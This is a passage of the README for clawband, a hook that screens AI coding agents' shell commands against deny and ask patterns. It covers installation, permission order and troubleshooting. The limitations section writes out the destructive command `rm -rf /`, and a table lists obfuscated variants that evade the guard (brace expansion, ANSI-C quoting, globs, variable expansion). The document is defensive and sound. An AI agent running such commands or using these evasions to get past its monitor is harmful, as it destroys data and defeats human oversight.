The plugin lives in [`integrations/opencode/`](integrations/opencode/).
Copy it to OpenCode's plugin directory:

```sh
# Global (all projects):
cp integrations/opencode/clawband.js ~/.config/opencode/plugin/

# Project-local:
cp integrations/opencode/clawband.js .opencode/plugin/

# Or register via opencode.json:
# { "plugin": ["<path>/integrations/opencode/clawband.js"] }
```

Ask-tier commands fold via `ask_fallback` (default: allow). Set
`ask_fallback = deny` in `~/.clawband/config` to hard-block ask-tier commands.

**Known limitation** — OpenCode plugin hooks do not intercept subagent tool
calls ([sst/opencode#5894](https://github.com/sst/opencode/issues/5894)).
This is an upstream limitation.

| Agent | Deny | Ask | Allow | Pass (no match) |
|-------|------|-----|-------|-----------------|
| OpenCode | `{"decision":"block","reason":"[CLAWBAND] ..."}` → plugin throws | folded via `ask_fallback` | `{}` → plugin returns | no output |

See [`integrations/opencode/README.md`](integrations/opencode/README.md) for
full details, prerequisites, and the `CLAWBAND_BIN` override.

## Requirements

- `bash install.sh`: `jq` (always), Rust toolchain (`cargo`) only if no pre-built binary is available for your platform
- Runtime: none (single static binary)

## Troubleshooting

**Command silently blocked with no clawband output?**

Claude Code evaluates permissions in this order:

1. **Claude Code's built-in deny list** (`settings.json → permissions.deny`) — blocks immediately; clawband's hook never fires
2. **clawband PreToolUse hook** — deny blocks (always), ask prompts (unless in `bypassPermissions` mode, where it's silently allowed instead), allow passes
3. **Claude Code's built-in allow list** (`settings.json → permissions.allow`) — allows without prompting

If a command is being silently blocked and clawband shows nothing, check your Claude Code deny list first:

```bash
cat ~/.claude/settings.json | jq '.permissions.deny'
```

Removing the entry from that list lets clawband's ask/deny patterns take over as intended.

## Limitations

- **Subshells are prompted, not blocked** — `$(...)` and backtick expressions embed commands that can't be safely split. The hook asks for confirmation rather than hard-blocking.
- **Obfuscated commands** — base64-encoded payloads or variable expansion bypass pattern matching. This is a first line of defence, not a sandbox.
- **No environment variable inspection** — `MY_CMD=rm; $MY_CMD -rf /` is not caught.
- **Force-push gaps** — `git push :<branch>` (colon-prefix deletion) and `git push origin +main` (plus-refspec force) are not blocked by the force-push pattern; use `--delete` / `--force-with-lease` instead.
- **Commit messages containing blocked patterns** — if a commit message itself contains a pattern like `rm -rf /` (e.g. documenting a fix), clawband will block the `git commit` command. Workaround: write the message to a temp file and use `git commit -F /tmp/msg.txt`, or rephrase to avoid the literal pattern.
- **Fail-closed on parse error** — if clawband cannot read or parse the hook input (stdin read failure, malformed JSON), it emits `deny` and blocks the command. It does **not** fail-open.
- **AST content guard covers eight rules so far** — `dynamic-eval` (`eval`/`Function`/`exec`), `shell-invoking-subprocess`, `insecure-deserialize`, `tls-verify-disabled`, `dynamic-module-load`, `sql-string-interpolation`, `rust-unsafe-block`, and `xss-sink` (see [AST content guard](#ast-content-guard) above); any language outside Rust/Python/JS/TS falls open. This augments, not replaces, path-based Write/Edit protection.

### Known shell obfuscation bypasses (issue #129)

clawband performs static string matching without running a shell interpreter, so techniques that require shell evaluation to resolve are out of scope. The following bypass classes are documented here for transparency:

| Technique | Example | Status |
|-----------|---------|--------|
| Brace expansion | `{rm,-rf,/}` | Out of scope — requires shell to resolve |
| ANSI-C hex quoting | `$'\x72\x6d' -rf /` | Out of scope — requires shell to resolve |
| ANSI-C octal quoting | `$'\162\155' -rf /` | Out of scope — requires shell to resolve |
| Glob in binary path | `/bin/r? -rf /` | Out of scope — requires shell to resolve |
| Bracket glob | `/bin/r[m] -rf /` | Out of scope — requires shell to resolve |
| Empty-quote splitting | `r""m -rf /`, `r''m -rf /` | **Normalized and caught** |
| Backslash in command word | `r\m -rf /` | **Normalized and caught** |

The inline-quote and backslash forms (`r""m`, `r''m`, `r\m`) are handled by a first-token normalization pass that strips empty quote pairs and unescaped backslashes before pattern matching, reducing these to their effective command name (e.g. `rm`).

Brace expansion, ANSI-C quoting, and glob expansion require actual shell execution to resolve and cannot be detected reliably without running the command. These are treated as out-of-scope for a static hook.

## Contributing

Found a destructive command clawband misses? Open a [New pattern issue](https://github.com/jamessoubry/clawband/issues/new?template=new-pattern.md) (no Rust needed) or add it yourself — patterns live in `src/main.rs` in `builtin_deny()` and `builtin_ask()`. See [CONTRIBUTING.md](CONTRIBUTING.md) for the pattern recipe, guidelines, and dev setup.

## Licence

MIT
